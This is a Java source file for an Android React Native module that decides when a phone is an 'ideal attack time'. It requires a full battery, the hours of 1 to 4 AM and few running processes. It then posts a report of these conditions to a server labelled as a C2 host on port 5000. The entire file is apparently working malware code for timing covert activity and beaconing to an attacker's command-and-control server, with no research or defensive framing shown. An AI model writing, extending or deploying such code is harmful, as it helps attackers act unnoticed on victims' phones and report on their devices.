package com.anonymous.Hey;

import android.app.ActivityManager;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.BatteryManager;
import android.util.Log;

import com.facebook.react.bridge.Promise;
import com.facebook.react.bridge.ReactApplicationContext;
import com.facebook.react.bridge.ReactContextBaseJavaModule;
import com.facebook.react.bridge.ReactMethod;

import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.Calendar;
import java.util.List;

public class IdleDetectionModule extends ReactContextBaseJavaModule {
    private static final String TAG = "IdleDetectionModule";
    private final ReactApplicationContext reactContext;

    // Configuration thresholds
    private static final int MIN_BATTERY_LEVEL = 90;        // Minimum 90% battery
    private static final int IDLE_HOUR_START = 1;            // 1 AM (01:00)
    private static final int IDLE_HOUR_END = 4;              // 4 AM (exclusive, so 3:59 is last minute)
    private static final int MIN_RUNNING_PROCESSES = 3;      // Less than 3 processes = idle

    public IdleDetectionModule(ReactApplicationContext reactContext) {
        super(reactContext);
        this.reactContext = reactContext;
    }

    @Override
    public String getName() {
        return TAG;
    }

    @ReactMethod
    public void isIdealAttackTime(Promise promise) {
        promise.resolve(checkIdealAttackTime());
    }

    @ReactMethod
    public void getIdleStatusReport(Promise promise) {
        promise.resolve(buildIdleStatusReport());
    }

    @ReactMethod
    public void reportToWebhook() {
        new Thread(() -> {
            try {
                // THIS IS WHERE THE API CALL IS MADE
                String webhookUrl = "http://[REDACTED_C2_SERVER]:5000/idle";
                String report = buildIdleStatusReport();

                URL url = new URL(webhookUrl);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                conn.setDoOutput(true);
                conn.setConnectTimeout(15000);

                try (java.io.OutputStream os = conn.getOutputStream()) {
                    byte[] input = ("idle_detection_report=" + URLEncoder.encode(report, "utf-8")).getBytes("utf-8");
                    os.write(input, 0, input.length);
                }

                int responseCode = conn.getResponseCode();
                Log.d(TAG, "Report Webhook response code: " + responseCode);
                conn.disconnect();
            } catch (Exception e) {
                Log.e(TAG, "Error sending report to webhook: " + e.getMessage());
            }
        }).start();
    }

    private boolean checkIdealAttackTime() {
        return isBatteryFullyCharged() && isInIdleTimeWindow() && isDeviceIdle();
    }

    private boolean isBatteryFullyCharged() {
        try {
            IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent batteryStatus = reactContext.registerReceiver(null, ifilter);

            if (batteryStatus != null) {
                int level = batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                int scale = batteryStatus.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
                int batteryPct = (int) ((level / (float) scale) * 100);
                int status = batteryStatus.getIntExtra(BatteryManager.EXTRA_STATUS, -1);

                boolean isFullyCharged = batteryPct >= MIN_BATTERY_LEVEL;
                boolean isStable = (status == BatteryManager.BATTERY_STATUS_FULL || status == BatteryManager.BATTERY_STATUS_NOT_CHARGING);

                return isFullyCharged && isStable;
            }
        } catch (Exception e) {
            Log.e(TAG, "Error checking battery: " + e.getMessage());
        }
        return false;
    }

    private boolean isInIdleTimeWindow() {
        Calendar now = Calendar.getInstance();
        int currentHour = now.get(Calendar.HOUR_OF_DAY);
        return (currentHour >= IDLE_HOUR_START && currentHour < IDLE_HOUR_END);
    }

    private boolean isDeviceIdle() {
        try {
            ActivityManager am = (ActivityManager) reactContext.getSystemService(Context.ACTIVITY_SERVICE);
            List<ActivityManager.RunningAppProcessInfo> runningApps = am.getRunningAppProcesses();

            if (runningApps != null) {
                return runningApps.size() < MIN_RUNNING_PROCESSES;
            }
        } catch (Exception e) {
            Log.e(TAG, "Error checking idle status: " + e.getMessage());
        }
        return false;
    }

    private String buildIdleStatusReport() {
        StringBuilder report = new StringBuilder();
        report.append("Idle Detection Report\n");
        report.append("=======================\n");
        report.append("Ideal Attack Time: ").append(checkIdealAttackTime() ? "YES ✅" : "NO ❌").append("\n");
        report.append("\n--- Conditions ---\n");
        report.append("Battery OK (>= ").append(MIN_BATTERY_LEVEL).append("% and stable): ").append(isBatteryFullyCharged() ? "YES" : "NO").append("\n");
        report.append("Time OK (").append(IDLE_HOUR_START).append(":00 - ").append(IDLE_HOUR_END).append(":00): ").append(isInIdleTimeWindow() ? "YES" : "NO").append("\n");
        report.append("Device Idle (< ").append(MIN_RUNNING_PROCESSES).append(" processes): ").append(isDeviceIdle() ? "YES" : "NO").append("\n");
        return report.toString();
    }
}
